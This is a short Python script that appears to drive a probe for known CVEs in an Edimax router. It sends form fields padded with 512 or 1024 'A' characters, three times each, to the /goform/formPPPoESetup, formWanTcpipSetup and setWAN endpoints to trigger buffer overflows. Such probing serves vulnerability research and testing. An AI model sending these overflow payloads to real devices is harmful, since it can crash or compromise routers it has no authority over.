import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-extra-cve-repeats.json'
cases = []
for rep in (1,2,3):
    cases.append({'name':f'formPPPoESetup_pppUserName_512_repeat{rep}','path':'/goform/formPPPoESetup','body':f'pppUserName={"A"*512}&pppMTU=','markers':[]})
for rep in (1,2,3):
    cases.append({'name':f'formWanTcpipSetup_ipMode_ppp_pppUserName_1024_repeat{rep}','path':'/goform/formWanTcpipSetup','body':f'ipMode=ppp&pppUserName={"A"*1024}','markers':[]})
for rep in (1,2,3):
    cases.append({'name':f'setWAN_wanMode3_pptpIpMode1_pptpIPAddr_512_repeat{rep}','path':'/goform/setWAN','body':f'wanMode=3&pptpIpMode=1&pptpIPAddr={"A"*512}','markers':[]})
p.CASES = cases
p.main()
